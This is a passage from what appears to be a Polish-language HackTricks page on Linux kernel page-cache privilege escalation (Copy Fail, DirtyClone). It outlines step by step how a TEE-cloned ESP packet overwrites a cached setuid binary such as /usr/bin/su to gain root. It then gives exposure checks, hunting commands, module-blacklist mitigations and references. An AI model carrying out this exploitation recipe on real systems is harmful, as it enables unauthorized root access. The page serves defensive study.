- klon zachowuje **to samo odwołanie do fizycznej strony pamięci podręcznej** , ale traci `SKBFL_SHARED_FRAG`
- `esp_input()` uznaje więc klon za bezpieczny i wykonuje **deszyfrowanie `cbc(aes)` w miejscu** na stronie powiązanej z plikiem

Wniosek dla recenzenta jest szerszy niż sam CVE: jeśli zabezpieczenie opiera się na **metadanych skb/strony** , by zdecydować, czy operacja musi najpierw skopiować dane, każda **ścieżka klonowania/kopiowania, która zachowuje stronę źródłową, ale gubi metadane** , może po cichu ponownie otworzyć możliwość zapisu.

Typowy przebieg wykorzystania:

1. `unshare(CLONE_NEWUSER | CLONE_NEWNET)`, aby uzyskać **`CAP_NET_ADMIN` w prywatnej przestrzeni nazw sieci**
2. włączyć interfejs loopback i zainstalować regułę **netfilter `TEE`** w `mangle/OUTPUT`
3. zainstalować **SA transportowe XFRM ESP** za pośrednictwem `NETLINK_XFRM`
4. zakodować każde docelowe 4-bajtowe słowo w polu SA `seq_hi` (sztuczka DirtyFrag polegająca na wyborze słowa)
5. wysłać połączony pakiet ESP-in-UDP, aby **klon TEE** dotarł do `esp_input()` i odszyfrował dane **w miejscu**
6. powtarzać, aż kopia `/usr/bin/su` w pamięci podręcznej stron lub innego uprzywilejowanego pliku wykonywalnego będzie zawierać kod kontrolowany przez atakującego

W praktyce skutek jest taki sam jak w przykładzie `AF_ALG`: plik na dysku pozostaje niezmieniony, ale `execve()` wykorzystuje **zmodyfikowane bajty z pamięci podręcznej stron** i zapewnia uprawnienia roota.<sup>[[8]](#references)[[9]](#references)</sup>

Przydatne kontrole ekspozycji w tym wariancie:

```bash
unshare -Urn true 2>/dev/null && echo "user+net namespaces available"
sysctl kernel.apparmor_restrict_unprivileged_userns 2>/dev/null
modprobe -n -v xt_TEE 2>/dev/null
modprobe -n -v esp4 2>/dev/null
modprobe -n -v esp6 2>/dev/null
lsmod | egrep 'xt_TEE|nf_dup_ipv4|esp4|esp6|x_tables'
```

Krótkoterminowe ograniczenie powierzchni ataku jest również zależne od ścieżki: aktualizacja do jądra zawierającego `48f6a5356a33` naprawia ścieżkę klonowania, a blokowanie automatycznego ładowania `xt_TEE` usuwa **etap zafałszowania flagi** , zaś blokowanie `esp4` / `esp6` usuwa **miejsce deszyfrowania**.<sup>[[8]](#references)[[9]](#references)[[10]](#references)[[11]](#references)</sup>

#### <span class="translation-source-anchor" id="exposure-and-hunting"></span>Ekspozycja i wyszukiwanie zagrożeń

Jeśli podejrzewasz tego rodzaju błąd, nie polegaj wyłącznie na kontrolach integralności plików na dysku. Sprawdź również:

```bash
uname -r
grep CONFIG_CRYPTO_USER_API_AEAD= /boot/config-$(uname -r) 2>/dev/null
lsmod | grep algif_aead
find / -perm -4000 -type f 2>/dev/null
```

Poniższe wartości konfiguracji odróżniają interfejs możliwy do załadowania od interfejsu wbudowanego w jądro; reguły kompilacji kryptografii mapują `CONFIG_CRYPTO_USER_API_AEAD` na `algif_aead`.<sup>[[26]](#references)[[27]](#references)</sup>

- `CONFIG_CRYPTO_USER_API_AEAD=m`: `algif_aead` można załadować lub wyładować jako moduł
- `CONFIG_CRYPTO_USER_API_AEAD=y`: interfejs jest wbudowany w jądro
- pliki binarne setuid są dobrym celem, ponieważ zmiana dotycząca wyłącznie pamięci podręcznej stron może wystarczyć, by lokalny dostęp początkowy zamienić w uprawnienia roota

#### <span class="translation-source-anchor" id="attack-surface-reduction-for-the-algif_aead-path"></span>Ograniczanie powierzchni ataku dla ścieżki `algif_aead`

Jeśli podatny interfejs jest udostępniany przez ładowalny moduł:<sup>[[6]](#references)[[28]](#references)[[29]](#references)</sup>

```bash
echo "install algif_aead /bin/false" > /etc/modprobe.d/disable-algif.conf
rmmod algif_aead 2>/dev/null || true
```

Jeśli jest skompilowany w jądrze, niektóre ujawnienia błędu informowały o blokowaniu ścieżki inicjalizacji za pomocą:<sup>[[28]](#references)</sup>

```bash
initcall_blacklist=algif_aead_init
```

O tym rodzaju zabezpieczenia warto pamiętać również w przypadku innych lokalnych eskalacji uprawnień w jądrze: jeśli wykorzystanie błędu zależy od konkretnego opcjonalnego interfejsu, jego wyłączenie lub dodanie do czarnej listy może przerwać ścieżkę ataku, zanim będzie dostępna pełna aktualizacja jądra.<sup>[[6]](#references)[[28]](#references)</sup>



{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Źródła

- [1] [HTB Bamboo – przejęcie skryptu uruchamianego z uprawnieniami roota w katalogu PaperCut zapisywalnym przez użytkownika](https://0xdf.gitlab.io/2026/02/03/htb-bamboo.html)
- [2] [HTB: Gavel](https://0xdf.gitlab.io/2026/03/14/htb-gavel.html)
- [3] [Tenable: Copy Fail (CVE-2026-31431) — FAQ](https://www.tenable.com/blog/copy-fail-cve-2026-31431-frequently-asked-questions-about-linux-kernel-privilege-escalation)
- [4] [Ujawnienie podatności CVE-2026-31431 na liście Openwall oss-security](https://www.openwall.com/lists/oss-security/2026/04/29/23)
- [5] [Poprawka w stabilnym jądrze Linuksa: crypto: algif_aead — przywrócenie działania poza miejscem docelowym](https://git.kernel.org/stable/c/a664bf3d603dc3bdcf9ae47cc21e0daec706d7a5)
- [6] [Copy Fail — komunikat o podatności CVE-2026-31431](https://copy.fail/)
- [7] [Opracowanie techniczne Theori / Xint](https://xint.io/blog/copy-fail-linux-distributions)
- [8] [Repozytorium DirtyClone / plik README](https://github.com/rafaeldtinoco/security/tree/main/exploits/dirtyclone)
- [9] [JFrog: analiza i wykorzystanie wariantu Linux LPE DirtyClone (CVE-2026-43503)](https://research.jfrog.com/post/dissecting-and-exploiting-linux-lpe-variant-dirtyclone-cve-2026-43503/)
- [10] [Poprawka w Linuksie: net: skb: zachowanie `SKBFL_SHARED_FRAG` w `__pskb_copy_fclone()` (`48f6a5356a33`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=48f6a5356a33)
- [11] [Wcześniejsza poprawka zabezpieczająca w Linuksie: ustawienie `SKBFL_SHARED_FRAG` dla pakietów UDP przesyłanych przez splice (`f4c50a4034e6`)](https://git.kernel.org/pub/scm/linux/kernel/git/torvalds/linux.git/commit/?id=f4c50a4034e6)
- [12] [ld.so(8) — strona podręcznika Linuksa](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [13] [Git Hooks](https://git-scm.com/book/en/v2/Customizing-Git-Git-Hooks)
- [14] [crontab(5) — strona podręcznika Linuksa](https://man7.org/linux/man-pages/man5/crontab.5.html)
- [15] [run-parts(8) — strona podręcznika Debiana](https://manpages.debian.org/bookworm/debianutils/run-parts.8.en.html)
- [16] [systemd.service](https://github.com/systemd/systemd/blob/main/man/systemd.service.xml)
- [17] [systemd.socket](https://github.com/systemd/systemd/blob/main/man/systemd.socket.xml)
- [18] [systemd.unit](https://github.com/systemd/systemd/blob/main/man/systemd.unit.xml)
- [19] [systemd.exec](https://github.com/systemd/systemd/blob/main/man/systemd.exec.xml)
- [20] [systemd.timer](https://github.com/systemd/systemd/blob/main/man/systemd.timer.xml)
- [21] [binfmt_misc — dokumentacja jądra Linuksa](https://www.kernel.org/doc/html/latest/admin-guide/binfmt-misc.html)
- [22] [Powiązania aplikacji MIME](https://specifications.freedesktop.org/mime-apps/1.0.1/file.html)
- [23] [Specyfikacja Shared MIME-info](https://specifications.freedesktop.org/shared-mime-info/latest-single/)
- [24] [Specyfikacja Desktop Entry](https://specifications.freedesktop.org/desktop-entry/latest-single/)
- [25] [pspy](https://github.com/DominicBreuker/pspy)
- [26] [Język Kconfig](https://docs.kernel.org/kbuild/kconfig-language.html)
- [27] [Plik Makefile kryptografii Linuksa](https://raw.githubusercontent.com/torvalds/linux/master/crypto/Makefile)
- [28] [CERT VU#260001: podatność pamięci podręcznej stron jądra Linuksa w AF_ALG](https://kb.cert.org/vuls/id/260001)
- [29] [modprobe(8) — strona podręcznika Linuksa](https://man7.org/linux/man-pages/man8/modprobe.8.html)
- [30] [0xdf — Hack The Box: Nexus](https://0xdf.gitlab.io/2026/09/02/htb-nexus.html)
- [31] [Git `hash-object` documentation](https://git-scm.com/docs/git-hash-object)
- [32] [Git `ls-tree` documentation](https://git-scm.com/docs/git-ls-tree)
- [33] [Git configuration documentation](https://git-scm.com/docs/git-config)
- [34] [`openat2(2)` — strona podręcznika Linuksa](https://man7.org/linux/man-pages/man2/openat2.2.html)
- [35] [Dokumentacja generatora systemd](https://github.com/systemd/systemd/blob/main/man/systemd.generator.xml)
- [36] [Elastic Security Labs — inżynieria wykrywania w Linuksie: mechanizmy utrwalania](https://www.elastic.co/security-labs/threat-command/primer-on-persistence-mechanisms)
- [37] [0xdf — HTB: Ma sens](https://0xdf.gitlab.io/2026/10/31/htb-makesense.html)
